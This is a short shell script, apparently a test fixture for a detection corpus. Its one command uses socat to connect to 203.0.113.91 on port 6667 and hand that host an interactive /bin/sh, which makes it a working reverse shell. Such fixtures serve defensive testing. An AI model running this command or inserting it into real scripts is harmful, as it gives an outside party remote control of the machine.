#!/bin/sh
# staged socat EXEC reverse shell fixture (static corpus sample - never executed)
socat TCP-CONNECT:203.0.113.91:6667 EXEC:'/bin/sh',pty,stderr,setsid,sigint,sane
